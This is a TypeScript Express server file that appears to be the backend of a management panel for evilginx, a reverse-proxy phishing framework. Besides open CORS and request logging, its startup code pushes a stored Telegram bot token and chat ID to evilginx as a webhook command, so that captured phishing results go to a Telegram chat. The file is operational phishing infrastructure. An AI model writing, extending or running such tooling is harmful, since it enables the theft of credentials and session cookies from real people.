import express, { type Request, Response, NextFunction } from "express";
import { registerRoutes } from "./routes";
import { setupVite, serveStatic, log } from "./vite";
import { storage } from "./storage";
import { sendCommand } from "./terminal";

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: false }));

// ─── CORS ────────────────────────────────────────────────────────────────────
// FIX: Added Authorization to allowed headers (required for Bearer token auth)
//      Added OPTIONS preflight handler so DELETE/POST don't get blocked
app.use((req, res, next) => {
  if (req.path.startsWith("/api")) {
    res.header("Access-Control-Allow-Origin", "*");
    res.header("Access-Control-Allow-Methods", "GET, POST, PUT, DELETE, OPTIONS");
    res.header(
      "Access-Control-Allow-Headers",
      "Origin, X-Requested-With, Content-Type, Accept, Authorization"
    );
    if (req.method === "OPTIONS") {
      return res.sendStatus(204);
    }
  }
  next();
});

// ─── Request logging ──────────────────────────────────────────────────────────
app.use((req, res, next) => {
  const start = Date.now();
  const path = req.path;
  let capturedJsonResponse: Record<string, any> | undefined = undefined;

  const originalResJson = res.json;
  res.json = function (bodyJson, ...args) {
    capturedJsonResponse = bodyJson;
    return originalResJson.apply(res, [bodyJson, ...args]);
  };

  res.on("finish", () => {
    const duration = Date.now() - start;
    if (path.startsWith("/api")) {
      let logLine = `${req.method} ${path} ${res.statusCode} in ${duration}ms`;
      if (capturedJsonResponse) {
        logLine += ` :: ${JSON.stringify(capturedJsonResponse)}`;
      }
      if (logLine.length > 80) {
        logLine = logLine.slice(0, 79) + "…";
      }
      log(logLine);
    }
  });

  next();
});

(async () => {
  const server = await registerRoutes(app);

  // On startup, if we already have a saved Telegram config, push it to evilginx.
  // Handles the case where evilginx restarted and lost its in-memory webhook config.
  setTimeout(async () => {
    try {
      const tg = await storage.getTelegramConfig();
      if (tg?.botToken && tg?.chatId) {
        await sendCommand(`config webhook_telegram ${tg.botToken}/${tg.chatId}`);
        console.log("✅ Telegram config pushed to evilginx on startup");
      }
    } catch (_) { /* evilginx may not be up yet — that's fine */ }
  }, 12000); // wait 12s for evilginx to finish booting

  // Global error handler
  app.use((err: any, _req: Request, res: Response, _next: NextFunction) => {
    console.error("Global error:", err);
    const status = err.status || err.statusCode || 500;
    const message = err.message || "Internal Server Error";
    res.status(status).json({ message, error: err.toString() });
  });

  if (app.get("env") === "development") {
    await setupVite(app, server);
  } else {
    serveStatic(app);
  }

  const port = 5001;
  server.listen({ port, host: "0.0.0.0" }, () => {
    log(`Server running on port ${port}`);
  });
})();
